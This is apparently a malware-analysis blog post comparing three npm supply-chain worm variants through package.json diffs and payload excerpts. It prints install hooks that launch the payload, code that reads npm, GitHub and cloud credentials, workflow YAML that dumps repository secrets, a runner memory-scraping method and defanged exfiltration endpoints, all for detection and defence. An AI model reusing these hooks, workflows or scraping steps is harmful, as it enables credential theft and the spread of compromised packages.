---
title: "Shai-Hulud Deep Dive: From the Original to Second Coming and Mini"
published: 2026-10-08
description: "Comparing credential collection and exfiltration in original Shai-Hulud and later variants through release diffs for @ctrl/tinycolor, @asyncapi/cli, and @antv/adjust"
tags: ["npm", "Supply Chain Security", "Shai-Hulud", "Malware Analysis", "CI/CD"]
image: "/posts/shai-hulud-diff-analysis/cover.png"
category: "Security"
lang: "en"
urlSlug: "shai-hulud-diff-analysis"
translationKey: "shai-hulud-diff-analysis"
draft: false
---

Hello! In the [previous post](/en/posts/shai-hulud-campaign/), I covered the broader Shai-Hulud campaign. This post follows actual package diffs from the original `@ctrl/tinycolor` sample through Second Coming's `@asyncapi/cli` and the Mini AntV case in `@antv/adjust`.

This time, I will focus on **where the code gets credentials and keys, and how it sends them out**. We will start with the original sample, then compare how the later cases change collection targets and token reuse. Every diff compares **a baseline and a malicious release of the same package**.

## Samples and reading guide

| Case | Baseline → malicious release | Added files | Main focus |
| --- | --- | --- | --- |
| Original · September 2025 | `@ctrl/tinycolor` `4.1.0 → 4.1.1` | `bundle.js` | Local tokens, home directory scans, and cloud secrets |
| Second Coming · November 2025 | `@asyncapi/cli` `4.1.1 → 4.1.3` | `setup_bun.js`, `bun_environment.js` | Recovering Actions secrets through artifacts and reusing them |
| Mini AntV case · May 19, 2026 | `@antv/adjust` `0.2.5 → 0.3.5` | Root `index.js` | Runner memory, additional secret stores, and encrypted exfiltration |

In all three pairs, **`package.json` is the only existing file that changes, and executable files are added**. The package's normal functionality can remain intact while an install script runs the new file with the installation process's access to credentials.

## Original — @ctrl/tinycolor

### Install diff: an execution path added to a color library

Below is the complete saved `package.json` diff.

```diff
--- normal_raw/package/package.json
+++ malicious_raw/package/package.json
@@ -1,6 +1,6 @@
 {
   "name": "@ctrl/tinycolor",
-  "version": "4.1.0",
+  "version": "4.1.1",
   "description": "Fast, small color manipulation and conversion for JavaScript",
   "author": "Scott Cooper <scttcper@gmail.com>",
   "publishConfig": {
@@ -34,7 +34,8 @@
     "docs:build": "typedoc --out demo/dist/docs --hideGenerator --tsconfig tsconfig.build.json src/public_api.ts",
     "test": "vitest run",
     "test:watch": "vitest",
-    "test:ci": "vitest run --coverage --reporter=default --reporter=junit --outputFile=./junit.xml"
+    "test:ci": "vitest run --coverage --reporter=default --reporter=junit --outputFile=./junit.xml",
+    "postinstall": "node bundle.js"
   },
   "devDependencies": {
     "@ctrl/eslint-config": "4.0.14",
@@ -56,4 +57,4 @@
   "engines": {
     "node": ">=14"
   }
-}
+}
\ No newline at end of file
```

Starting at `main()` near the end of the bundle and tracing its modules reveals three collection paths.

| Collection path | Available data or access | Intended result |
| --- | --- | --- |
| Local environment | Environment variables, `.npmrc`, GitHub CLI, home directory | npm and GitHub tokens, secrets in files |
| Cloud APIs | Locally available AWS and GCP credentials | Values from Secrets Manager / Secret Manager |
| GitHub Actions | A recovered GitHub token used to write workflows | Secrets made available when a workflow runs |

### 1. npm and GitHub tokens: reading existing developer credentials

The first source of an npm token is `NPM_TOKEN`. If it is absent, execution moves to `parseNpmToken()`.

```js
let re = process.env.NPM_TOKEN;
re || (re = (0, _lib_utils__WEBPACK_IMPORTED_MODULE_1__.parseNpmToken)() ?? void 0);
```

The parser reads **`.npmrc` in the current working directory, then `.npmrc` in the user's home directory**, returning the first value that matches this expression.

```js
const r = /(?:_authToken|:_authToken)=([a-zA-Z0-9\-._~+/]+=*)/,
  n = t ? [t] : [te.join(process.cwd(), ".npmrc"), te.join(re.homedir(), ".npmrc")];
```

This retrieves an existing `_authToken` from the development environment; it does not request a new credential from npm.

GitHub follows a similar pattern. `GitHubModule.getToken()` prefers `GITHUB_TOKEN` and otherwise reads the output of `gh auth token`. A developer's existing GitHub CLI login therefore becomes another token source.

| Target | Lookup order | Interpretation |
| --- | --- | --- |
| npm | `NPM_TOKEN` → working-directory `.npmrc` → home `.npmrc` | `/-/whoami` identifies the user; package publishing permission is separate |
| GitHub | `GITHUB_TOKEN` → `gh auth token` | `isAuthenticated()` only checks token presence; `getUser()` performs the user lookup |


### 2. TruffleHog: finding secrets left in the home directory

Beyond directly reading tokens, the payload uses TruffleHog. If the executable is missing from the working directory, it prepares one from the official release. These two excerpts show where the scan actually runs.

```js
const le = ["filesystem", t, "--json", "--results=verified"];
```

```js
const t = (0, te.spawn)(this.binaryPath, le, {
  cwd: ie.homedir(),
  env: process.env,
  stdio: ["pipe", "pipe", "pipe"]
})
```

The default target `t` in `scanFilesystem()` is `.`, but the child process's `cwd` is the user's home directory. It therefore scans **files in the home directory rather than the package directory**.

- `--results=verified` is an output filter passed to the tool.
- The default timeout is 90 seconds, and standard output is accumulated as a string.
- That output enters the exfiltration object. npm propagation in `main()` runs in a separate parallel branch, so **this does not establish that tokens found by TruffleHog are fed directly into republishing**.

### 3. AWS and GCP: using credentials to retrieve secret values

The AWS module considers `AWS_PROFILE` or `default`, along with profile names from `~/.aws/credentials` and `~/.aws/config`. The following code uses a profile's credentials to request identity information from STS.

```js
const t = (0, re.fromIni)({profile: r}),
  n = new F.STSClient({region: "us-east-1", credentials: t}),
  te = await n.send(new F.GetCallerIdentityCommand({}));
```

After selecting the first validated profile, it calls `ListSecrets` and `GetSecretValue` across 14 fixed regions. The resulting `secretString` and `secretBinary` fields hold **actual Secrets Manager values readable with those permissions**.

For GCP, `GoogleAuth` supplies the project and authentication client, and `SecretManagerServiceClient` retrieves the secret list and values.

```js
const n = `projects/${this.projectInfo.projectId}/secrets/${t}/versions/${r}`,
  [F] = await this.secretsClient.accessSecretVersion({name: n}),
  te = F.payload?.data?.toString();
```

The default argument in `getSecretValue(t, r="latest")` selects each secret's `latest` version.

Both paths connect **local credentials → service API → stored secret values**. The payload can steal credentials themselves and use available credentials to retrieve additional secrets.

### 4. Actions secrets: using the workflow execution context

For secrets beyond local files, the payload turns to GitHub Actions. The embedded `processor.sh`, launched by `GitHubModule.extraction()`, checks for `repo` and `workflow` scopes, then writes a separate branch and `.github/workflows/shai-hulud-workflow.yml` in target repositories.

The collection sequence is:

1. Configure the inserted workflow to run on `push`.
2. Place `${{ toJSON(secrets) }}` in the `CONTENTS` environment variable.
3. Send the value to an external webhook and also print it to logs after two Base64 passes.

The embedded destination is shown below in defanged form.

```text
hxxps://webhook[.]site/bb8ca5f6-4175-45d2-b042-fc9ebb8170b7
```

The plaintext does not come from the secrets listing API; **the job extracts secrets supplied to the workflow when it runs**.

### 5. Exfiltration: data.json in a public repository

`main()` combines the results into one object and passes it to `makeRepo("Shai-Hulud", ...)`.

| Field | Data included for exfiltration |
| --- | --- |
| `environment` | All of `process.env`, without filtering variable names |
| `modules.github`, `modules.npm` | Recovered tokens and related lookup results |
| `modules.aws.secrets`, `modules.gcp.secrets` | Secret values successfully read through the APIs |
| `modules.truffleHog` | Home directory scan output, status, and errors |

`makeRepo()` creates a public repository named `Shai-Hulud` **under the account associated with the token it uses**, then writes `data.json`. Looking only for a fixed attacker-owned account would miss this design.

The Contents API's `content` value receives three Base64 passes.

```js
content: Buffer.from(
  Buffer.from(
    Buffer.from(r).toString("base64")
  ).toString("base64")
).toString("base64")
```

The outermost layer is the API's file-content transport format, leaving two layers in the stored file. **Base64 is not encryption and can be reversed without a secret key.**

The original sample collects tokens and secrets accessible during installation and sends them through public repositories and workflow output paths. npm propagation separately uses the initially recovered token to try to insert the same payload and install command into other packages.

## Second Coming — @asyncapi/cli

> **The key change from the original is broader GitHub token discovery and the recovery of Actions secrets through artifacts for reuse as npm token candidates.**

### Install diff: a Node loader leading to a Bun payload

Below is the complete `package.json` diff for the collected `4.1.1 → 4.1.3` pair.

```diff
--- normal_raw/package/package.json
+++ malicious_raw/package/package.json
@@ -1,7 +1,7 @@
 {
   "name": "@asyncapi/cli",
   "description": "All in one CLI for all AsyncAPI tools",
-  "version": "4.1.1",
+  "version": "4.1.3",
   "author": "@asyncapi",
   "bin": {
     "asyncapi": "./bin/run_bin"
@@ -200,7 +200,8 @@
     "api:docker": "docker run -it -p 80:80 asyncapi/server-api",
     "api:build:docker": "docker build -t asyncapi/server-api -f ./src/apps/api/Dockerfile .",
     "api:build": "rimraf lib && npm run generate:languages && tsc && tsc-alias --project tsconfig.json",
-    "api:test": ""
+    "api:test": "",
+    "preinstall": "node setup_bun.js"
   },
   "types": "lib/index.d.ts"
-}
+}
\ No newline at end of file
```

The execution chain is `preinstall` -> `setup_bun.js` -> Bun -> `bun_environment.js`. The loader finds or installs Bun, then runs the payload already included in the npm release. As in the original, the attack adds an installation path while leaving the normal implementation files intact.

### 1. GitHub tokens: looking at environment values

npm token discovery retains the original `NPM_TOKEN → .npmrc` sequence. GitHub's `dq.findGitHubTokenEnvVars()` changes it.

| Source | Original | Second Coming |
| --- | --- | --- |
| Environment variables | Only `GITHUB_TOKEN` | First value across the environment starting with `ghp_` or `gho_` |
| GitHub CLI | `gh auth token` | The same prefix check also applies to CLI output |
| Publicly leaked data | This fallback path was not identified | Recover a token from another repository's `contents.json` |

A matching prefix makes a value a candidate regardless of its variable name. Token types outside this prefix check are not automatically selected.

If the local token is missing or the exfiltration repository cannot be created, `dq.fetchToken()` tries the following path:

1. Search repositories for `"Sha1-Hulud: The Second Coming."`. The last character of `Sha1` is the digit `1`.
2. Read `main/contents.json` from a result and decode Base64 to obtain JSON.
3. Extract `modules.github.token` and check it against a 200 response from `GET /user`.
4. Configure a new GitHub client with the recovered token.

**In short, leaked tokens can become an authentication source for the next infection.**

### 2. Actions secrets: recovering artifacts instead of using a webhook

The original workflow sent secrets to a webhook and logs. Second Coming's `ky1()` → `mq.processReposStream()` has **the payload retrieve the workflow's results itself**.

| Stage | Behavior in the code |
| --- | --- |
| Select targets | Pass up to 50 repositories meeting the recent-update condition; skip those whose Actions secrets list has a count of zero |
| Write a workflow | Create `.github/workflows/formatter_123456789.yml` on a separate branch |
| Extract secrets | Use `DATA: ${{ toJSON(secrets)}}` to write `format.json` |
| Upload an artifact | Upload the file under the name `formatting` |
| Retrieve and clean up | Read JSON from the run's artifact ZIP, then attempt to delete the run and branch |

Although named `Code Formatter`, the workflow's data source is **the secrets made available to the workflow**. The secrets listing API is used to select targets; it does not return plaintext values.

Recovered values go into `actionsSecrets.json`. If local npm token validation fails, values in each object matching the following condition are passed to `El()`.

```js
for (let [_0x11c4f3, _0x402786] of Object['entries'](_0x5998e5))
  if (typeof _0x402786 === "string" && _0x402786['startsWith']("npm_")) {
```

This connects **Actions secrets -> `npm_` token candidates -> further propagation attempts**.

### 3. Cloud and file scanning

| Target | Change from the original | Limit on actual collection |
| --- | --- | --- |
| AWS | Adds env, SSO, tokenFile, container, instance, and process providers alongside file profiles; 17 regions and pagination | The array accumulation bug below |
| GCP | Searches projects, then reads each secret's `latest` version | Selects only the first project result |
| Azure | Adds `DefaultAzureCredential` → Key Vault listing → `getSecret()` | Uses the first subscription and requires resource and secret read permissions |
| TruffleHog | Home scan timeout increases from 90 to 600 seconds; JSON lines are parsed into a `findings` array | No `--results=verified` filter, so result selection differs from the original |

AWS credential discovery covers more sources, but `WX.runSecrets()` contains this code:

```js
_0x1dbe92["concat"](
  await _0x388e01["listAndRetrieveAllSecrets"]()
);
```

`concat()` returns a new array. Because that return value is discarded, **secrets do not accumulate in this function's returned array even if retrieval succeeds**.

Azure support goes beyond an SDK being bundled. `aL0()` calls `Eq.listAndRetrieveAllSecrets()` and places its return value in `azure.secrets`, connecting the entry point to the exfiltration object.

### 4. Exfiltration results

The public repository now has a random 18-character name and the description `Sha1-Hulud: The Second Coming.`. Data is separated by purpose.

| File | Contents |
| --- | --- |
| `contents.json` | System information, GitHub token, and user lookup result |
| `environment.json` | All environment variables |
| `cloud.json` | Return values from the AWS, GCP, and Azure collectors |
| `truffleSecrets.json` | Parsed TruffleHog findings and raw output |
| `actionsSecrets.json` | Secret objects recovered from workflow artifacts |

Each file depends on its branch and write operation succeeding. As in the original, two Base64 layers remain in the stored files; this is still not encryption.

The more important change in Second Coming is **how stolen values are reused**. GitHub tokens from public repositories can help establish another exfiltration path, while npm tokens from Actions artifacts feed further propagation attempts.

## Mini AntV case — @antv/adjust

> **The key difference from the preceding cases is a broader collection scope: beyond files and environment variables, it includes current runner memory, Kubernetes, Vault, and password manager CLIs.**

### Install diff: direct Bun execution and a Git dependency

Below is the complete `package.json` diff for `0.2.5 → 0.3.5`.

```diff
--- normal_raw/package/package.json
+++ malicious_raw/package/package.json
@@ -1,6 +1,6 @@
 {
   "name": "@antv/adjust",
-  "version": "0.2.5",
+  "version": "0.3.5",
   "description": "The adjust module for G2, F2.",
   "main": "lib/index.js",
   "module": "esm/index.js",
@@ -23,7 +23,8 @@
     "lib": "run-p lib:*",
     "build": "run-s clean lib",
     "ci": "run-s build coverage",
-    "coveralls": "cat ./coverage/lcov.info | coveralls"
+    "coveralls": "cat ./coverage/lcov.info | coveralls",
+    "preinstall": "bun run index.js"
   },
   "dependencies": {
     "@antv/util": "~2.0.0",
@@ -88,5 +89,8 @@
     "f2"
   ],
   "author": "https://github.com/orgs/antvis/people",
-  "license": "MIT"
-}
+  "license": "MIT",
+  "optionalDependencies": {
+    "@antv/setup": "github:antvis/G2#1916faa365f2788b6e193514872d51a242876569"
+  }
+}
\ No newline at end of file
```

The malicious entry point is `preinstall`, which runs the newly added root `index.js`.


### 1. Bringing file, environment, and CLI results together

Initial collection in `Z2()` calls `zo` -> `vo` -> `ko` in sequence.

| Collector | Source | Main data of interest |
| --- | --- | --- |
| `zo` | OS-specific file and glob lists | `.npmrc`, `.env`, SSH keys, cloud credential files, kubeconfig, Docker configuration, and more |
| `vo` | `process.env`, `gh auth token` | Environment variables and GitHub CLI tokens |
| `ko` | Runner memory in Linux GitHub Actions | Traces of secrets supplied to the current job |

Files are collected up to 5 MiB per item. Content identified as binary is stored with a `BASE64:` prefix.

`S.success()` serializes results and creates `matches` using **regular expressions registered with that collector**. `Po.ingest()` receives those results and starts token checks. The npm connection appears in the following code.

```js
// Recovered Po.handleNpmTokens() code
for (let _0x295898 of _0x4d3cb8) {
  let _0x5114b9 = await m7(_0x295898);
  await new Ro(_0x5114b9)["execute"]();
}
```

The chain is **npm token in a collection result -> permission checks in `m7()` -> republishing through `Ro`**. This expands the input paths beyond Second Coming's Actions artifact reuse.

`m7()` checks the token list for conditions including `bypass_2fa === true` and package `write` permission.

### 2. Finding secrets in Runner.Worker memory

One of Mini's most notable additions is `ko`. The artifact approach runs a new workflow, while this collector tries to read **data already held by the current runner**.

```js
// Entry condition in ko.execute()
if (!this["isGitHubActions"] || !this["isLinuxRunner"])
  return this["failure"]("Not Actions or Linux");
```

The constructor sets these conditions from `GITHUB_ACTIONS === "true"` and `RUNNER_OS === "Linux"`.

The subsequent data flow has four steps:

1. **Find the process:** Look for `Runner.Worker` in `/proc/<pid>/cmdline`.
2. **Read memory:** Pass embedded Python `q7` to `sudo python3`, then read `/proc/<pid>/mem` across readable regions listed in `/proc/<pid>/maps`.
3. **Extract secrets:** `V2()` removes NUL bytes and searches for the form `"name":{"value":"...","isSecret":true}`.
4. **Return results:** Organize names and values alongside repository and workflow information, the number found, and dump size.


### 3. AWS, Kubernetes, Vault, and password manager CLIs

The following collectors run after initial collection.

```js
[new Do(), new Xo(), new Fo(), new ao(), new $o(), new fo()]
```

| Class | Intended data | Authentication and permissions used |
| --- | --- | --- |
| `Do` | AWS SSM Parameter Store values | Available AWS credentials, read and decryption permissions |
| `Xo` | AWS Secrets Manager secrets | Regional list and value-read permissions |
| `Fo` | AWS account, ARN, and user identity | STS validation; results primarily describe identity rather than secret contents |
| `ao` | Base64-decoded `data` from Kubernetes Secrets | Service account or kubeconfig token, API access, and RBAC permissions |
| `$o` | Vault KV v1/v2 values | Environment or file tokens, or Kubernetes/AWS IAM authentication conditions |
| `fo` | Output from `op`, `bw`, `pass`, and `gopass` | Installed CLIs and usable sessions or authentication methods |

AWS results are combined with `push(...ids)` and `Object.assign()`, unlike Second Coming's discarded `concat()` return value. Kubernetes and Vault continue the pattern of using existing access to read additional secrets.


### 4. Actions artifact collection remains

If the initial results contain a valid GitHub PAT/OAuth token, `Io` is added. It checks workflow scope, then writes `.github/workflows/codeql.yml` in up to 5 repositories with secrets.

The recovered workflow takes its data from:

```yaml
    env:
      VARIABLE_STORE: ${{ toJSON(secrets) }}
```

The receiving step writes those secrets to a file.

```yaml
      - name: Copilot Setup
        run: echo "$VARIABLE_STORE" > format-results.txt
```

The workflow is named `Run Copilot`, and its path resembles CodeQL, but its actual behavior is to upload `format-results.txt` as an artifact. The payload's `R1()` reads that file from the ZIP, while `P1()` attempts to clean up the run and branch.

**Workflow insertion → artifact retrieval** remains similar to Second Coming. In Mini, however, recovered values return through the common collection path and connect to `Po → m7 → Ro`. Repository write access, workflow permissions, and execution policies still apply.

### 5. The transmitted payload

Mini's `eu.createEnvelope()` transforms collected results in this order:

**JSON -> gzip -> AES-256-GCM encryption -> transmission object**

```js
// Excerpt of encryption in eu.createEnvelope()
_0x502c81 = _0x2bfbd9["randomBytes"](0x20),
_0x919746 = _0x2bfbd9["randomBytes"](0xc),
_0x4cf9d2 = _0x2bfbd9["publicEncrypt"]({
  'key': G7,
  'padding': _0x2bfbd9["constants"]["RSA_PKCS1_OAEP_PADDING"],
  'oaepHash': "sha256"
}, _0x502c81),
_0x6eccff = _0x2bfbd9["createCipheriv"](
  "aes-256-gcm", _0x502c81, _0x919746
);
```

| Element | Construction |
| --- | --- |
| Symmetric key | A fresh 32-byte key each time |
| IV | A fresh 12-byte value each time |
| `envelope` | Base64 of the concatenated `IV · ciphertext · tag` |
| `key` | The symmetric key encrypted with embedded public key `G7` using RSA-OAEP/SHA-256, then Base64-encoded |

For the original and Second Coming, decoding Base64 exposed the JSON. Mini's envelope **cannot be read as plaintext by Base64 decoding alone**. This transmission encryption uses a different key and serves a different purpose from the encryption of embedded resources recovered during analysis.

The HTTPS sender `lr` and GitHub sender `_r` share this format. The default HTTPS destination is shown below in defanged form.

```text
hxxps://t[.]m-kosche[.]com:443/api/public/otel/v1/traces
```

The GitHub sender creates a public repository with a random name and the description `niagA oG eW ereH :duluH-iahS`. Results are written to `results/results-<timestamp>-<counter>.json`.

## Comparing the three cases

| Aspect | Original | Second Coming | Mini AntV sample |
| --- | --- | --- | --- |
| Local tokens | Named environment variables, `.npmrc`, `gh` | npm path retained; GitHub environment values searched | Pattern matching on file, environment, and CLI results |
| Secrets in files | TruffleHog home scan | Longer home scan and parsed findings | Built-in file collection and common result processing |
| Actions secrets | Workflow → webhook and logs | Workflow → artifact retrieval | Artifact approach plus current runner memory |
| Service APIs | AWS Secrets Manager, GCP Secret Manager | More AWS credential sources, GCP, Azure Key Vault | AWS SSM and Secrets Manager, Kubernetes, Vault, password CLIs |
| Exfiltration | Public `Shai-Hulud/data.json` | Five purpose-specific files in a public repository | Encrypted objects over HTTPS or in a public repository |
| Data protection | Base64, no encryption | Base64, no encryption | AES-GCM + RSA, with a separate disclosed-token exception |
| Reuse of collected values | Initial npm token propagation is separate from TruffleHog | npm tokens from Actions; GitHub tokens from public repositories | Tokens from results with registered patterns; GitHub tokens from commits |

The differences become clearer when we follow **how collection results feed subsequent authentication and propagation**. A broader collection scope can still produce limited transmitted data because of missing permissions or bugs in result accumulation.

## Detection: what happens after the install process reads a secret?

For these samples, I think detection should follow **install entry point -> credential access -> external writes** rather than focusing on file names or Bun usage.

GitHub serves as **an exfiltration destination, an execution environment for secret collection, and a source of reusable tokens**. The contacted domain alone cannot identify its role, and names such as `Code Formatter`, `CodeQL`, and `Copilot` do not establish whether the data a workflow reads and sends is benign.

With Mini, even a captured request body may reveal only ciphertext. Separate `token` fields and commit messages may still use reversible encoding, so those need separate review.

## Closing thoughts

All three releases use lifecycle execution to open an installation-time execution path and use permissions already available in the development environment.

The original illustrates collection of local tokens and secrets from the home directory and cloud services. Second Coming recovers and reuses Actions secrets, while Mini brings runner memory and additional secret stores into a common collection path.

The central thread I followed is **credential source -> code that reads it -> result destination -> exfiltration or reuse**. I think detecting this activity calls for examining that behavior, from the entry point through credential theft and reuse, rather than relying only on strings or domain names.

## Analysis materials and references

<details>
<summary>Sample sources, hashes, and analysis scope</summary>

- [tinycolor 4.1.1 archive](https://github.com/DataDog/malicious-software-packages-dataset/blob/6894a19488438132de460273c09d5fc7944c1a47/samples/npm/compromised_lib/%40ctrl%40tinycolor/4.1.1/2025-09-15-%40ctrl_tinycolor-v4.1.1.zip)
- [AsyncAPI CLI 4.1.3 archive](https://github.com/DataDog/malicious-software-packages-dataset/blob/6894a19488438132de460273c09d5fc7944c1a47/samples/npm/compromised_lib/%40asyncapi%40cli/4.1.3/2025-11-24-%40asyncapi_cli-v4.1.3.zip)

```text
bundle.js
SHA-256: 46faab8ab153fae6e80e7cca38eab363075bb524edd79e42269217a083628f09
```

```text
setup_bun.js
SHA-256: a3894003ad1d293ba96d77881ccd2071446dc3f65f434669b49b3da92421901a

bun_environment.js
SHA-256: 62ee164b9b306250c1172583f138c9614139264f889fa99614903c12755468d0
```

```text
index.js
SHA-256: a68dd1e6a6e35ec3771e1f94fe796f55dfe65a2b94560516ff4ac189390dfa1c
```

</details>

- [Campaign overview](/en/posts/shai-hulud-campaign/)
- [Socket: Tinycolor supply chain investigation](https://socket.dev/blog/tinycolor-supply-chain-attack-affects-40-packages)
- [Wiz: Original Shai-Hulud](https://www.wiz.io/blog/shai-hulud-npm-supply-chain-attack)
- [Wiz: Shai-Hulud 2.0](https://www.wiz.io/blog/shai-hulud-2-0-ongoing-supply-chain-attack)
- [Microsoft: Mini Shai Hulud and the AntV case](https://www.microsoft.com/en-us/security/blog/2026/05/20/mini-shai-hulud-compromised-antv-npm-packages-enable-ci-cd-credential-theft/)
- [Socket: AntV package compromise](https://www.socket.dev/blog/antv-packages-compromised)
- [npm: lifecycle scripts](https://docs.npmjs.com/cli/v11/using-npm/scripts/)
- [GitHub: using secrets in workflows](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets)

<!-- Author notes: local source directories relative to the capstone workspace.
npm-analysis/output/shai-hulud-blog-sources/01_original_2025-09/samples/01_tinycolor
npm-analysis/output/shai-hulud-blog-sources/02_second_coming_2025-11/samples/03_asyncapi-cli
npm-analysis/output/shai-hulud-blog-sources/03_mini_2026-05/samples/01_antv-adjust
Use meta.json, raw_manifest.json, diff_manifest.json, and diffs_by_file/ as evidence.
Update the publication date when publishing and complete both language versions.
-->
